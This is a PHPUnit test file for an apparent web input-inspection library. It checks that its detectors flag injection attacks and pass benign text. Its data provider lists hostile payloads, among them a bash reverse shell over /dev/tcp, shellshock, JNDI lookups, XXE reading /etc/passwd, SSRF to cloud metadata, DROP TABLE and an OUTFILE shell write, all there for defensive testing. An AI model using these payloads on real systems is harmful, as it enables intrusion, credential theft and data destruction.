<?php

declare(strict_types=1);

namespace Guardian\Tests\Unit;

use Guardian\Detection\CodeInjectionDetector;
use Guardian\Detection\CommandInjectionDetector;
use Guardian\Detection\CrlfDetector;
use Guardian\Detection\InputDetector;
use Guardian\Detection\NoSqlDetector;
use Guardian\Detection\Signal;
use Guardian\Detection\SqlInjectionDetector;
use Guardian\Detection\SsrfDetector;
use Guardian\Detection\TraversalDetector;
use Guardian\Detection\XssDetector;
use Guardian\Inspection\Input;
use Guardian\Inspection\Normalizer;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;

final class DetectorTest extends TestCase
{
    private static function best(InputDetector $d, string $value, string $source = Input::QUERY, bool $isKey = false): ?Signal
    {
        $input = new Input($source, 'p', $value, $isKey);
        $best = null;
        foreach (Normalizer::variants($value) as $variant) {
            foreach ($d->inspect($input, $variant) as $s) {
                if ($best === null || $s->score > $best->score) {
                    $best = $s;
                }
            }
        }

        return $best;
    }

    /** @return iterable<string, array{0: class-string<InputDetector>, 1: string, 2: string}> */
    public static function attacks(): iterable
    {
        yield 'sqli tautology' => [SqlInjectionDetector::class, "' OR '1'='1", 'sqli.tautology'];
        yield 'sqli numeric tautology' => [SqlInjectionDetector::class, '5 AND 1=1', 'sqli.tautology'];
        yield 'sqli union' => [SqlInjectionDetector::class, '-1 UNION ALL SELECT 1,2,3', 'sqli.union'];
        yield 'sqli union comments' => [SqlInjectionDetector::class, '1/**/UNION/**/SELECT/**/1', 'sqli.union'];
        yield 'sqli versioned comment' => [SqlInjectionDetector::class, '1 /*!50000UNION*/ /*!50000SELECT*/ 1', 'sqli.union'];
        yield 'sqli time' => [SqlInjectionDetector::class, "1' AND SLEEP(5)#", 'sqli.time_based'];
        yield 'sqli waitfor' => [SqlInjectionDetector::class, "'; WAITFOR DELAY '0:0:5'--", 'sqli.time_based'];
        yield 'sqli stacked' => [SqlInjectionDetector::class, '1; DROP TABLE users', 'sqli.stacked'];
        yield 'sqli comment truncation' => [SqlInjectionDetector::class, "admin'--", 'sqli.comment_truncation'];
        yield 'sqli order by' => [SqlInjectionDetector::class, "1' ORDER BY 5--", 'sqli.column_probe'];
        yield 'sqli error based' => [SqlInjectionDetector::class, '1 AND extractvalue(1,concat(0x7e,version()))', 'sqli.error_based'];
        yield 'sqli outfile' => [SqlInjectionDetector::class, "1' INTO OUTFILE '/var/www/x.php'", 'sqli.file_write'];
        yield 'xss script' => [XssDetector::class, '<script>alert(1)</script>', 'xss.tag'];
        yield 'xss handler' => [XssDetector::class, '<img src=x onerror=alert(1)>', 'xss.event_handler'];
        yield 'xss attribute breakout' => [XssDetector::class, '" onmouseover="alert(1)', 'xss.attribute_breakout'];
        yield 'xss js breakout' => [XssDetector::class, "';alert(1)//", 'xss.js_breakout'];
        yield 'xss script url' => [XssDetector::class, 'javascript:alert(1)', 'xss.script_url'];
        yield 'xss entity encoded url' => [XssDetector::class, '<a href="&#106;avascript:alert(1)">', 'xss.script_url'];
        yield 'xss tab in scheme' => [XssDetector::class, "java\tscript:alert(1)", 'xss.script_url'];
        yield 'xss angular' => [XssDetector::class, "{{constructor.constructor('alert(1)')()}}", 'xss.template_injection'];
        yield 'traversal' => [TraversalDetector::class, '../../../etc/passwd', 'traversal.dotdot'];
        yield 'traversal windows' => [TraversalDetector::class, '..\\..\\..\\windows\\win.ini', 'traversal.dotdot'];
        yield 'traversal wrapper' => [TraversalDetector::class, 'php://filter/convert.base64-encode/resource=index.php', 'traversal.stream_wrapper'];
        yield 'traversal absolute' => [TraversalDetector::class, '/proc/self/environ', 'traversal.sensitive_file'];
        yield 'command chaining' => [CommandInjectionDetector::class, '127.0.0.1; cat /etc/passwd', 'command.chaining'];
        yield 'command glued' => [CommandInjectionDetector::class, '127.0.0.1|whoami', 'command.chaining'];
        yield 'command substitution' => [CommandInjectionDetector::class, '$(id)', 'command.substitution'];
        yield 'command ifs' => [CommandInjectionDetector::class, ';cat${IFS}/etc/passwd', 'command.evasion'];
        yield 'command reverse shell' => [CommandInjectionDetector::class, 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1', 'command.reverse_shell'];
        yield 'shellshock' => [CommandInjectionDetector::class, '() { :; }; /bin/id', 'command.shellshock'];
        yield 'php tag' => [CodeInjectionDetector::class, '<?php system("id"); ?>', 'code.php_tag'];
        yield 'php obfuscated' => [CodeInjectionDetector::class, 'eval(base64_decode("aWQ="))', 'code.php_obfuscated_exec'];
        yield 'object injection' => [CodeInjectionDetector::class, 'O:8:"stdClass":0:{}', 'code.php_object_injection'];
        yield 'jndi' => [CodeInjectionDetector::class, '${jndi:ldap://x/a}', 'code.jndi'];
        yield 'jndi obfuscated' => [CodeInjectionDetector::class, '${${lower:j}${::-n}di:rmi://x/a}', 'code.jndi'];
        yield 'twig ssti' => [CodeInjectionDetector::class, "{{['id']|filter('system')}}", 'code.ssti'];
        yield 'xxe' => [CodeInjectionDetector::class, '<!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]>', 'xxe.external_entity'];
        yield 'oast' => [CodeInjectionDetector::class, 'http://abc123.oastify.com', 'scanner.oast_domain'];
        yield 'ssrf metadata' => [SsrfDetector::class, 'http://169.254.169.254/latest/', 'ssrf.metadata'];
        yield 'ssrf decimal ip' => [SsrfDetector::class, 'http://2130706433/', 'ssrf.obfuscated_ip'];
        yield 'ssrf gopher' => [SsrfDetector::class, 'gopher://127.0.0.1:6379/_x', 'ssrf.scheme'];
        yield 'ssrf nip.io' => [SsrfDetector::class, 'http://169.254.169.254.nip.io/', 'ssrf.metadata'];
        yield 'crlf' => [CrlfDetector::class, "x\r\nSet-Cookie: a=b", 'crlf.header_injection'];
        yield 'nosql value' => [NoSqlDetector::class, '{"$where": "sleep(100)"}', 'nosql.operator'];
    }

    /** @param class-string<InputDetector> $class */
    #[DataProvider('attacks')]
    public function testDetectsAttack(string $class, string $payload, string $expectedId): void
    {
        $signal = self::best(new $class(), $payload);
        self::assertNotNull($signal, "No signal for {$payload}");
        self::assertSame($expectedId, $signal->id);
        self::assertGreaterThanOrEqual(70, $signal->score, "Score too low for {$payload}");
        self::assertSame('query:p', $signal->location);
    }

    /** @return iterable<string, array{0: string}> */
    public static function benign(): iterable
    {
        foreach (["O'Reilly and sons", "It's 5 o'clock; time to go", 'Tips & more', 'select one option', 'Union Station',
            '<p>Hello <b>world</b></p>', '<a href="https://example.com">x</a>', 'I love javascript: the good parts',
            'Hello -- world', '1 or 2 people', 'rock & roll', 'cat lovers unite', "Jones' and Smith's houses",
            'Use `ls -la` to list files', '{"necessary":true,"analytics":false}', 'C:\\Users\\Public', '5 > 3', 'a=1, b=2',
            '"Where were you?" she asked.', 'Wait for delay at the gate', 'sleep(8 hours)', '50% off', 'P@ssw0rd!'] as $v) {
            yield $v => [$v];
        }
    }

    #[DataProvider('benign')]
    public function testIgnoresBenignValue(string $value): void
    {
        foreach ([SqlInjectionDetector::class, XssDetector::class, TraversalDetector::class, CommandInjectionDetector::class, CodeInjectionDetector::class, SsrfDetector::class, CrlfDetector::class, NoSqlDetector::class] as $class) {
            foreach ([Input::QUERY, Input::BODY] as $source) {
                $s = self::best(new $class(), $value, $source);
                self::assertTrue($s === null || $s->score < 40, sprintf('%s flagged "%s" as %s (%.0f)', $class, $value, $s?->id, $s?->score));
            }
        }
    }

    public function testNoSqlOperatorKey(): void
    {
        $s = self::best(new NoSqlDetector(), '$ne', Input::QUERY, true);
        self::assertSame('nosql.operator', $s?->id);
        self::assertNull(self::best(new NoSqlDetector(), '$price', Input::QUERY, true));
    }

    public function testCrlfIgnoredInTextAreas(): void
    {
        self::assertNull(self::best(new CrlfDetector(), "Name\r\nLocation: Berlin", Input::BODY));
        self::assertNotNull(self::best(new CrlfDetector(), "Name\r\nLocation: http://evil", Input::QUERY));
    }

    public function testCommandLineStartsInTextAreasAreProse(): void
    {
        self::assertNull(self::best(new CommandInjectionDetector(), "Steps:\nls -la /tmp\ncat /etc/hosts", Input::BODY));
    }

    public function testSsrfIgnoresHeaders(): void
    {
        self::assertNull(self::best(new SsrfDetector(), 'http://localhost/', Input::HEADER));
    }

    public function testEvidenceIsSanitised(): void
    {
        $s = self::best(new XssDetector(), "<script>\x01alert(1)</script>");
        self::assertNotNull($s);
        self::assertStringNotContainsString("\x01", $s->evidence);
    }
}
